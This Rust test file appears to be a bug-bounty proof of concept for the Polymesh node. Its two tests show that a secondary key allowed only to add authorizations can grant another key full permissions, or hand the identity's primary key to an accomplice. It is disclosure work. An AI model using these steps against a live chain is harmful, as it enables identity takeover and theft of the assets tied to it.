// POLYMESH-BH-02 proof of concept.
//
// Append these two tests to `pallets/runtime/tests/src/identity_test.rs` in a
// `polymesh-node` checkout at `5823de6d7c640934d2a1520144aa414c361a5cc8`, then run:
//
//   SKIP_WASM_BUILD=1 cargo test -p polymesh-runtime-tests --locked --lib -- \
//     secondary_key_ --nocapture
//
// The tests rely on the imports already present at the top of identity_test.rs.

// PoC: a secondary key holding only `identity.add_authorization` can mint a new
// key with full permissions, bypassing the primary-key-only key-management path.
#[test]
fn secondary_key_can_grant_full_permissions() {
    ExtBuilder::default()
        .monied(true)
        .build()
        .execute_with(|| {
            use frame_support::traits::GetCallMetadata;

            let alice = User::new(Sr25519Keyring::Alice);
            let bob = User::new_with(alice.did, Sr25519Keyring::Bob);
            let charlie = User::new_with(alice.did, Sr25519Keyring::Charlie);

            // Bob is a limited secondary key: only `identity.add_authorization`.
            let bob_perms = Permissions::from_pallet_permissions(vec![PalletPermissions::new(
                PalletName::from("Identity"),
                SubsetRestriction::These(
                    [ExtrinsicName::from("add_authorization")]
                        .into_iter()
                        .collect(),
                ),
            )]);
            add_secondary_key_with_perms(alice.did, bob.acc(), bob_perms);

            // Bob creates a JoinIdentity authorization for Charlie with full permissions.
            let call = RuntimeCall::Identity(pallet_identity::Call::add_authorization {
                target: Signatory::Account(charlie.acc()),
                data: AuthorizationData::JoinIdentity(Permissions::default()),
                expiry: None,
            });
            pallet_permissions::with_call_metadata::<TestStorage, _>(
                call.get_call_metadata(),
                || {
                    Identity::add_authorization(
                        bob.origin(),
                        Signatory::Account(charlie.acc()),
                        AuthorizationData::JoinIdentity(Permissions::default()),
                        None,
                    )
                },
            )
            .expect("Bob should be able to add the authorization");

            let auth_id = get_last_auth_id(&Signatory::Account(charlie.acc()));
            assert_ok!(Identity::join_identity_as_key(charlie.origin(), auth_id));

            let charlie_sk = get_secondary_keys(alice.did)
                .into_iter()
                .find(|sk| sk.key == charlie.acc())
                .expect("Charlie joined Alice's identity");
            assert_eq!(charlie_sk.permissions, Permissions::default());
        });
}

// PoC: a secondary key holding only `identity.add_authorization` can rotate the
// identity's primary key to an accomplice, taking over the identity.
#[test]
fn secondary_key_can_rotate_primary_key() {
    ExtBuilder::default()
        .monied(true)
        .build()
        .execute_with(|| {
            use frame_support::traits::GetCallMetadata;

            let alice = User::new(Sr25519Keyring::Alice);
            let bob = User::new_with(alice.did, Sr25519Keyring::Bob);
            let charlie = User::new_with(alice.did, Sr25519Keyring::Charlie);

            let bob_perms = Permissions::from_pallet_permissions(vec![PalletPermissions::new(
                PalletName::from("Identity"),
                SubsetRestriction::These(
                    [ExtrinsicName::from("add_authorization")]
                        .into_iter()
                        .collect(),
                ),
            )]);
            add_secondary_key_with_perms(alice.did, bob.acc(), bob_perms);

            let call = RuntimeCall::Identity(pallet_identity::Call::add_authorization {
                target: Signatory::Account(charlie.acc()),
                data: AuthorizationData::RotatePrimaryKeyToSecondary(Permissions::empty()),
                expiry: None,
            });
            pallet_permissions::with_call_metadata::<TestStorage, _>(
                call.get_call_metadata(),
                || {
                    Identity::add_authorization(
                        bob.origin(),
                        Signatory::Account(charlie.acc()),
                        AuthorizationData::RotatePrimaryKeyToSecondary(Permissions::empty()),
                        None,
                    )
                },
            )
            .expect("Bob should be able to add the rotation authorization");

            let auth_id = get_last_auth_id(&Signatory::Account(charlie.acc()));
            assert_ok!(Identity::rotate_primary_key_to_secondary(
                charlie.origin(),
                auth_id
            ));

            assert_eq!(
                Identity::get_primary_key(alice.did).unwrap(),
                charlie.acc(),
                "Charlie became the primary key of Alice's identity"
            );
        });
}
